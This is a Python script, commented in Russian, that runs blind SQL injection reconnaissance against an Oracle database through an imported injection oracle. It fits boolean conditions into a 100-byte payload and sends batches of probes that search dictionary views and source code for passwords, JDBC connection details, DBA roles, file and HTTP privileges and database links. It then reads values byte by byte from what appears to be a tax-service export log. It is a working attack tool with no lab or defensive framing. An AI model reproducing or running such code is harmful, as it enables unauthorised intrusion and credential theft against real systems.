"""Разведка по словарям Oracle: токены в исходниках экземпляра, привилегии
учётной записи, каталоги DIRECTORY, внешние таблицы, журнал выгрузки МНС.

Все проверки — счётчики по словарям (быстрые сканы маленьких таблиц),
значения читаются побайтно в режиме, который влезает в 100 B.

    python3 pass_next.py recon
    python3 pass_next.py read
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_all as pa  # noqa: E402

ROOT = pa.ROOT
OUT = os.path.join(ROOT, 'data', 'grp', 'pass_next.json')
LOG = os.path.join(ROOT, 'data', 'grp', 'pass_next.log')


def log(msg):
    with open(LOG, 'a', encoding='utf-8') as fh:
        fh.write('%s  %s\n' % (time.strftime('%H:%M:%S'), msg))
    print(msg, flush=True)


# --- разведка ---------------------------------------------------------------
RECON = [
    # токены в исходниках экземпляра
    ('исходники: getConnection', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'getConnection')!=0)!=0"),
    ('исходники: setConnection', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'setConnection')!=0)!=0"),
    ('исходники: setPassword', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'setPassword')!=0)!=0"),
    ('исходники: oracle.jdbc', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'oracle.jdbc')!=0)!=0"),
    ('исходники: jdbc:oracle', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'jdbc:oracle')!=0)!=0"),
    ('исходники: DataSource', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'DataSource')!=0)!=0"),
    ('исходники: PRIVATE_JDBC', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'PRIVATE_JDBC')!=0)!=0"),
    ('исходники: DBMS_UTILITY', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'DBMS_UTILITY')!=0)!=0"),
    ('исходники: ALTER SESSION', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'ALTER SESSION')!=0)!=0"),
    ('исходники: PROXY', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'PROXY')!=0)!=0"),
    ('исходники: UTL_FILE', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'UTL_FILE')!=0)!=0"),
    ('исходники: DBMS_SCHEDULER', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'DBMS_SCHEDULER')!=0)!=0"),
    # привилегии учётной записи
    ('привилегия: EXECUTE UTL_FILE', "(SELECT COUNT(*) FROM USER_TAB_PRIVS WHERE INSTR(TABLE_NAME,'UTL_FILE')!=0)!=0"),
    ('привилегия: EXECUTE UTL_HTTP', "(SELECT COUNT(*) FROM USER_TAB_PRIVS WHERE INSTR(TABLE_NAME,'UTL_HTTP')!=0)!=0"),
    ('привилегия: EXECUTE DBMS_SCHEDULER', "(SELECT COUNT(*) FROM USER_TAB_PRIVS WHERE INSTR(TABLE_NAME,'DBMS_SCHEDULER')!=0)!=0"),
    ('роль DBA выдана', "(SELECT COUNT(*) FROM USER_ROLE_PRIVS WHERE INSTR(ROLE,'DBA')!=0)!=0"),
    ('системная: ANY DIRECTORY', "(SELECT COUNT(*) FROM USER_SYS_PRIVS WHERE INSTR(PRIVILEGE,'DIRECTORY')!=0)!=0"),
    ('системная: ANY TABLE', "(SELECT COUNT(*) FROM USER_SYS_PRIVS WHERE INSTR(PRIVILEGE,'ANY TABLE')!=0)!=0"),
    ('роли в сессии', "(SELECT COUNT(*) FROM SESSION_ROLES)!=0"),
    # каталоги и внешние таблицы
    ('каталогов DIRECTORY всего', "(SELECT COUNT(*) FROM ALL_DIRECTORIES)!=0"),
    ('каталог с PUMP', "(SELECT COUNT(*) FROM ALL_DIRECTORIES WHERE INSTR(DIRECTORY_NAME,'PUMP')!=0)!=0"),
    ('каталогов у нас', "(SELECT COUNT(*) FROM USER_DIRECTORIES)!=0"),
    ('привилегии на каталог PUMP', "(SELECT COUNT(*) FROM ALL_DIRECTORY_PRIVS WHERE INSTR(TABLE_NAME,'PUMP')!=0)!=0"),
    ('внешние таблицы', "(SELECT COUNT(*) FROM ALL_EXTERNAL_TABLES)!=0"),
    ('таблиц экспорта EXPORT000*', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'EXPORT000')!=0)!=0"),
    # журнал выгрузки
    ('журнал выгрузки: есть строки', "(SELECT COUNT(*) FROM EXPORT000087)!=0"),
    ('журнал выгрузки: 1-2 строки', "(SELECT COUNT(*) FROM EXPORT000087) BETWEEN 1 AND 2"),
    ('журнал выгрузки: 3-20 строк', "(SELECT COUNT(*) FROM EXPORT000087) BETWEEN 3 AND 20"),
    ('журнал выгрузки: 21-200 строк', "(SELECT COUNT(*) FROM EXPORT000087) BETWEEN 21 AND 200"),
    ('журнал выгрузки: файлы .DMP', "(SELECT COUNT(*) FROM EXPORT000087 WHERE INSTR(USER_FILE_NAME,'DMP')!=0)!=0"),
]

# --- пятый пакет: где именно в исходниках экземпляра лежат учётные данные ---
RECON5 = [
    ('password вне SYS', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'password')!=0 AND OWNER!='SYS')!=0"),
    ('PASSWORD вне SYS', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'PASSWORD')!=0 AND OWNER!='SYS')!=0"),
    ('passwd вне SYS', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'passwd')!=0 AND OWNER!='SYS')!=0"),
    ('PROXY вне SYS', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'PROXY')!=0 AND OWNER!='SYS')!=0"),
    ('UTL_FILE вне SYS', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'UTL_FILE')!=0 AND OWNER!='SYS')!=0"),
    ('пароль (кириллица)', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'парол')!=0)!=0"),
    ('IDENTIFIED BY', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'IDENTIFIED BY')!=0)!=0"),
    ('password в SYS', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'password')!=0 AND OWNER='SYS')!=0"),
    ('пароль в объектах (не исходник)', "(SELECT COUNT(*) FROM ALL_TAB_COMMENTS WHERE INSTR(COMMENTS,'парол')!=0)!=0"),
    ('комментарии: jdbc', "(SELECT COUNT(*) FROM ALL_TAB_COMMENTS WHERE INSTR(COMMENTS,'jdbc')!=0)!=0"),
]


# --- значения ---------------------------------------------------------------
READS = [
    ('min_file_name', "(SELECT MIN(USER_FILE_NAME) FROM EXPORT000087)", 60),
    ('max_file_name', "(SELECT MAX(USER_FILE_NAME) FROM EXPORT000087)", 60),
    ('min_job_name', "(SELECT MIN(JOB_NAME) FROM EXPORT000087)", 60),
    ('min_dir_path', "(SELECT MIN(DIRECTORY_PATH) FROM ALL_DIRECTORIES)", 90),
    ('max_dir_path', "(SELECT MAX(DIRECTORY_PATH) FROM ALL_DIRECTORIES)", 90),
]

# --- второй пакет разведки: токены, таблицы-конфиги, планировщик -----------
RECON2 = [
    ('исходники: CONNECT', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'CONNECT')!=0)!=0"),
    ('исходники: PASSWORD', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'PASSWORD')!=0)!=0"),
    ('исходники: password', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'password')!=0)!=0"),
    ('исходники: HOST', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'HOST')!=0)!=0"),
    ('исходники: SERVICE_NAME', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'SERVICE_NAME')!=0)!=0"),
    ('исходники: SID', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'SID')!=0)!=0"),
    ('исходники: URL', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'URL')!=0)!=0"),
    ('исходники: DSN', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'DSN')!=0)!=0"),
    ('исходники: LOGIN', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'LOGIN')!=0)!=0"),
    ('исходники: WALLET', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'WALLET')!=0)!=0"),
    ('исходники: ALTER USER', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'ALTER USER')!=0)!=0"),
    ('исходники: CREATE USER', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'CREATE USER')!=0)!=0"),
    ('исходники: SYS_CONTEXT', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'SYS_CONTEXT')!=0)!=0"),
    ('исходники: DBMS_SESSION', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'DBMS_SESSION')!=0)!=0"),
    ('исходники: SET ROLE', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'SET ROLE')!=0)!=0"),
    ('исходники: UTL_HTTP', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'UTL_HTTP')!=0)!=0"),
    ('исходники: UTL_TCP', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'UTL_TCP')!=0)!=0"),
    ('исходники: EXECUTE IMMEDIATE', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'EXECUTE IMMEDIATE')!=0)!=0"),
    ('таблица: JDBC', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'JDBC')!=0)!=0"),
    ('таблица: CONNECT', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'CONNECT')!=0)!=0"),
    ('таблица: CONFIG', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'CONFIG')!=0)!=0"),
    ('таблица: SETTING', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'SETTING')!=0)!=0"),
    ('таблица: CRED', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'CRED')!=0)!=0"),
    ('таблица: PWD', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'PWD')!=0)!=0"),
    ('таблица: PASSWORD', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'PASSWORD')!=0)!=0"),
    ('таблица: PROP', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'PROP')!=0)!=0"),
    ('таблица: LINK', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'LINK')!=0)!=0"),
    ('таблица: DUMP', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'DUMP')!=0)!=0"),
    ('таблица: ENV', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'ENV')!=0)!=0"),
    ('планировщик: jdbc', "(SELECT COUNT(*) FROM ALL_SCHEDULER_JOBS WHERE INSTR(JOB_ACTION,'jdbc')!=0)!=0"),
    ('планировщик: password', "(SELECT COUNT(*) FROM ALL_SCHEDULER_JOBS WHERE INSTR(JOB_ACTION,'password')!=0)!=0"),
    ('планировщик: expdp', "(SELECT COUNT(*) FROM ALL_SCHEDULER_JOBS WHERE INSTR(JOB_ACTION,'expdp')!=0)!=0"),
    ('планировщик: utl_file', "(SELECT COUNT(*) FROM ALL_SCHEDULER_JOBS WHERE INSTR(JOB_ACTION,'utl_file')!=0)!=0"),
    ('колонка: FILE в EXPORT000087', "(SELECT COUNT(*) FROM USER_TAB_COLUMNS WHERE INSTR(TABLE_NAME,'EXPORT000087')!=0 AND INSTR(COLUMN_NAME,'FILE')!=0)!=0"),
    ('колонка: DIRECTORY в EXPORT000087', "(SELECT COUNT(*) FROM USER_TAB_COLUMNS WHERE INSTR(TABLE_NAME,'EXPORT000087')!=0 AND INSTR(COLUMN_NAME,'DIRECTORY')!=0)!=0"),
    ('журнал: 201-500 строк', "(SELECT COUNT(*) FROM EXPORT000087) BETWEEN 201 AND 500"),
    ('журнал: 501-2000 строк', "(SELECT COUNT(*) FROM EXPORT000087) BETWEEN 501 AND 2000"),
    ('журнал: 2001-9999 строк', "(SELECT COUNT(*) FROM EXPORT000087) BETWEEN 2001 AND 9999"),
    ('таблиц EXPORT000: 1-2', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'EXPORT000')!=0) BETWEEN 1 AND 2"),
    ('таблиц EXPORT000: 3-10', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'EXPORT000')!=0) BETWEEN 3 AND 10"),
    ('таблиц EXPORT000: 11-30', "(SELECT COUNT(*) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'EXPORT000')!=0) BETWEEN 11 AND 30"),
    ('ролей выдано: 1-3', "(SELECT COUNT(*) FROM USER_ROLE_PRIVS) BETWEEN 1 AND 3"),
    ('ролей выдано: 4-20', "(SELECT COUNT(*) FROM USER_ROLE_PRIVS) BETWEEN 4 AND 20"),
]

READS2 = [
    ('min_export_table', "(SELECT MIN(TABLE_NAME) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'EXPORT000')!=0)", 40),
    ('max_export_table', "(SELECT MAX(TABLE_NAME) FROM ALL_TABLES WHERE INSTR(TABLE_NAME,'EXPORT000')!=0)", 40),
    ('min_role', "(SELECT MIN(ROLE) FROM USER_ROLE_PRIVS)", 40),
    ('max_role', "(SELECT MAX(ROLE) FROM USER_ROLE_PRIVS)", 40),
    ('min_dir_name', "(SELECT MIN(DIRECTORY_NAME) FROM ALL_DIRECTORIES)", 40),
    ('max_dir_name', "(SELECT MAX(DIRECTORY_NAME) FROM ALL_DIRECTORIES)", 40),
    ('min_job_id', "(SELECT MIN(JOB_ID) FROM EXPORT000087)", 40),
    ('max_job_id', "(SELECT MAX(JOB_ID) FROM EXPORT000087)", 40),
]

# --- третий пакет: где именно лежит JDBC-объект ---------------------------
RECON3 = [
    ('таблица PRIVATE_JDBC_WRAPPER (все схемы)', "(SELECT COUNT(*) FROM ALL_TABLES WHERE TABLE_NAME='PRIVATE_JDBC_WRAPPER')!=0"),
    ('таблица PRIVATE_JDBC_WRAPPER (наша схема)', "(SELECT COUNT(*) FROM USER_TABLES WHERE TABLE_NAME='PRIVATE_JDBC_WRAPPER')!=0"),
    ('пакет PRIVATE_JDBC_WRAPPER (наша схема)', "(SELECT COUNT(*) FROM USER_SOURCE WHERE NAME='PRIVATE_JDBC_WRAPPER')!=0"),
    ('строк исходника пакета: 1-2', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE NAME='PRIVATE_JDBC_WRAPPER') BETWEEN 1 AND 2"),
    ('строк исходника пакета: 3-10', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE NAME='PRIVATE_JDBC_WRAPPER') BETWEEN 3 AND 10"),
    ('строк исходника пакета: 11-50', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE NAME='PRIVATE_JDBC_WRAPPER') BETWEEN 11 AND 50"),
    ('строк исходника пакета: 51-200', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE NAME='PRIVATE_JDBC_WRAPPER') BETWEEN 51 AND 200"),
    ('строк исходника пакета: 201-999', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE NAME='PRIVATE_JDBC_WRAPPER') BETWEEN 201 AND 999"),
    ('объекты JDBC в нашей схеме', "(SELECT COUNT(*) FROM USER_SOURCE WHERE INSTR(NAME,'JDBC')!=0)!=0"),
    ('таблицы JDBC в нашей схеме', "(SELECT COUNT(*) FROM USER_TABLES WHERE INSTR(TABLE_NAME,'JDBC')!=0)!=0"),
    ('пакет: токен PW', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0 AND INSTR(TEXT,'PW')!=0)!=0"),
    ('пакет: токен CON', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0 AND INSTR(TEXT,'CON')!=0)!=0"),
    ('пакет: токен HOST', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0 AND INSTR(TEXT,'HOST')!=0)!=0"),
    ('пакет: токен URL', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0 AND INSTR(TEXT,'URL')!=0)!=0"),
    ('пакет: токен DSN', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0 AND INSTR(TEXT,'DSN')!=0)!=0"),
    ('пакет: токен SID', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0 AND INSTR(TEXT,'SID')!=0)!=0"),
    ('пакет: токен PROXY', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0 AND INSTR(TEXT,'PROXY')!=0)!=0"),
    ('пакет: токен UTL', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0 AND INSTR(TEXT,'UTL')!=0)!=0"),
    ('пакет: токен DBMS', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0 AND INSTR(TEXT,'DBMS')!=0)!=0"),
    ('пакет: токен EXEC', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0 AND INSTR(TEXT,'EXEC')!=0)!=0"),
    ('пакет: токен ROLE', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0 AND INSTR(TEXT,'ROLE')!=0)!=0"),
    ('пакет: токен PASS', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0 AND INSTR(TEXT,'PASS')!=0)!=0"),
    ('пакет: токен LINK', "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0 AND INSTR(TEXT,'LINK')!=0)!=0"),
]

READS3 = [
    ('owner_of_jdbc', "(SELECT MIN(OWNER) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0)", 40),
    ('min_jdbc_table', "(SELECT MIN(TABLE_NAME) FROM ALL_TABLES WHERE TABLE_NAME LIKE '%JDBC%')", 40),
    ('max_jdbc_table', "(SELECT MAX(TABLE_NAME) FROM ALL_TABLES WHERE TABLE_NAME LIKE '%JDBC%')", 40),
    ('owner_of_jdbc_table', "(SELECT MIN(OWNER) FROM ALL_TABLES WHERE TABLE_NAME LIKE '%JDBC%')", 40),
    ('jdbc_table_ours', "(SELECT COUNT(*) FROM USER_TABLES WHERE TABLE_NAME LIKE '%JDBC%')", 20),
    ('min_pwd_table', "(SELECT MIN(TABLE_NAME) FROM ALL_TABLES WHERE TABLE_NAME LIKE '%PWD%')", 40),
    ('min_cred_table', "(SELECT MIN(TABLE_NAME) FROM ALL_TABLES WHERE TABLE_NAME LIKE '%CRED%')", 40),
    ('min_env_table', "(SELECT MIN(TABLE_NAME) FROM ALL_TABLES WHERE TABLE_NAME LIKE '%ENV%')", 40),
    ('min_connect_table', "(SELECT MIN(TABLE_NAME) FROM ALL_TABLES WHERE TABLE_NAME LIKE '%CONNECT%')", 40),
]

# --- четвёртый пакет: цепочка доступа и тип JDBC-объекта -------------------
RECON4 = [
    ('объект JDBC: TABLE', "(SELECT COUNT(*) FROM ALL_OBJECTS WHERE OBJECT_TYPE='TABLE' AND INSTR(OBJECT_NAME,'JDBC')!=0)!=0"),
    ('объект JDBC: VIEW', "(SELECT COUNT(*) FROM ALL_OBJECTS WHERE OBJECT_TYPE='VIEW' AND INSTR(OBJECT_NAME,'JDBC')!=0)!=0"),
    ('объект JDBC: PACKAGE', "(SELECT COUNT(*) FROM ALL_OBJECTS WHERE OBJECT_TYPE='PACKAGE' AND INSTR(OBJECT_NAME,'JDBC')!=0)!=0"),
    ('объект JDBC: SYNONYM', "(SELECT COUNT(*) FROM ALL_OBJECTS WHERE OBJECT_TYPE='SYNONYM' AND INSTR(OBJECT_NAME,'JDBC')!=0)!=0"),
    ('объект JDBC: SEQUENCE', "(SELECT COUNT(*) FROM ALL_OBJECTS WHERE OBJECT_TYPE='SEQUENCE' AND INSTR(OBJECT_NAME,'JDBC')!=0)!=0"),
    ('объект JDBC: PROCEDURE', "(SELECT COUNT(*) FROM ALL_OBJECTS WHERE OBJECT_TYPE='PROCEDURE' AND INSTR(OBJECT_NAME,'JDBC')!=0)!=0"),
    ('объект JDBC: FUNCTION', "(SELECT COUNT(*) FROM ALL_OBJECTS WHERE OBJECT_TYPE='FUNCTION' AND INSTR(OBJECT_NAME,'JDBC')!=0)!=0"),
    ('синонимов JDBC', "(SELECT COUNT(*) FROM ALL_SYNONYMS WHERE INSTR(SYNONYM_NAME,'JDBC')!=0)!=0"),
    ('db-ссылки (все)', "(SELECT COUNT(*) FROM ALL_DB_LINKS)!=0"),
    ('db-ссылки (наши)', "(SELECT COUNT(*) FROM USER_DB_LINKS)!=0"),
    ('системная: ANY VIEW', "(SELECT COUNT(*) FROM USER_SYS_PRIVS WHERE INSTR(PRIVILEGE,'ANY VIEW')!=0)!=0"),
    ('системная: CREATE USER', "(SELECT COUNT(*) FROM USER_SYS_PRIVS WHERE INSTR(PRIVILEGE,'CREATE USER')!=0)!=0"),
    ('системная: CREATE PROCEDURE', "(SELECT COUNT(*) FROM USER_SYS_PRIVS WHERE INSTR(PRIVILEGE,'CREATE PROCEDURE')!=0)!=0"),
    ('системная: DROP ANY', "(SELECT COUNT(*) FROM USER_SYS_PRIVS WHERE INSTR(PRIVILEGE,'DROP ANY')!=0)!=0"),
    ('системная: ALTER ANY', "(SELECT COUNT(*) FROM USER_SYS_PRIVS WHERE INSTR(PRIVILEGE,'ALTER ANY')!=0)!=0"),
    ('системная: CREATE SESSION', "(SELECT COUNT(*) FROM USER_SYS_PRIVS WHERE INSTR(PRIVILEGE,'CREATE SESSION')!=0)!=0"),
    ('объектов в экземпляре', "(SELECT COUNT(*) FROM ALL_OBJECTS WHERE OBJECT_TYPE IN ('TABLE','VIEW') AND ROWNUM<=1)!=0"),
    ('пользователей всего', "(SELECT COUNT(*) FROM ALL_USERS WHERE ROWNUM<=1)!=0"),
]


def strict_fits(cond, mode):
    """Полезная нагрузка anchor: УНП(9) + 'AND(' (5) + условие + ')--' (3)."""
    overhead = 17 if mode == 'anchor' else 8
    return len((("x" * overhead + cond).encode('utf-8'))) <= pa.MAX_PAYLOAD


def choose(expr):
    """Режим, в котором условие на байт помещается: anchor — по индексу."""
    for mode in ('anchor', 'or'):
        if strict_fits("ASCII(SUBSTR(%s,1))BETWEEN 1 AND 255" % expr, mode):
            return mode
    for mode in ('anchor', 'or'):
        if strict_fits("ASCII(SUBSTR(%s,1))=32" % expr, mode):
            return mode
    return None


def read_bytes(expr, mode, maxlen):
    """Побайтное чтение без запроса длины: обрыв на первом нечитаемом байте."""
    with ThreadPoolExecutor(max_workers=10) as pool:
        values = list(pool.map(lambda p: pa.read_byte(expr, p, mode),
                                range(1, maxlen + 1)))
    out = bytearray()
    for value in values:
        if value is None:
            break
        out.append(value)
    return bytes(out).decode('cp1251', 'replace')


def recon(batch=1):
    doc = load_doc(batch)
    doc.setdefault('recon', {})
    pa.DEADLINE[0] = time.time() + 900

    def one(item):
        label, cond = item
        if not pa.fits(cond, 'or'):
            return label, 'не помещается'
        try:
            return label, bool(pa.oracle(cond, mode='or'))
        except Exception as exc:  # noqa: BLE001
            return label, 'ошибка: %s' % str(exc)[:50]

    items = {1: RECON, 2: RECON2, 3: RECON3, 4: RECON4, 5: RECON5}[batch]
    with ThreadPoolExecutor(max_workers=6) as pool:
        for label, value in pool.map(one, items):
            doc['recon'][label] = value
            log('  %-40s → %s' % (label, value))
            save_doc(doc, batch)
    log('запросов: %d' % pa.STATS['requests'])


def read(batch=1):
    doc = load_doc(batch)
    doc.setdefault('reads', {})
    pa.DEADLINE[0] = time.time() + 2400

    def one(item):
        key, expr, maxlen = item
        mode = choose(expr)
        if mode is None:
            return key, 'не помещается'
        try:
            return key, read_bytes(expr, mode, maxlen)
        except Exception as exc:  # noqa: BLE001
            return key, 'ошибка: %s' % str(exc)[:60]

    items = {1: READS, 2: READS2, 3: READS3}[batch]
    with ThreadPoolExecutor(max_workers=2) as pool:
        for key, value in pool.map(one, items):
            doc['reads'][key] = value
            log('  %-18s → %r' % (key, value))
            save_doc(doc, batch)
    log('запросов: %d' % pa.STATS['requests'])


def load_doc(batch=1):
    doc = {}
    path = out_path(batch)
    if os.path.exists(path):
        with open(path, encoding='utf-8') as fh:
            doc = json.load(fh)
    return doc


def out_path(batch=1):
    return OUT if batch == 1 else OUT.replace('.json', '.b%d.json' % batch)


def save_doc(doc, batch=1):
    with open(out_path(batch), 'w', encoding='utf-8') as fh:
        json.dump(doc, fh, ensure_ascii=False, indent=1)


if __name__ == '__main__':
    cmd = sys.argv[1]
    batch = int(sys.argv[2]) if len(sys.argv) > 2 else 1
    if cmd == 'recon':
        recon(batch)
    else:
        read(batch)
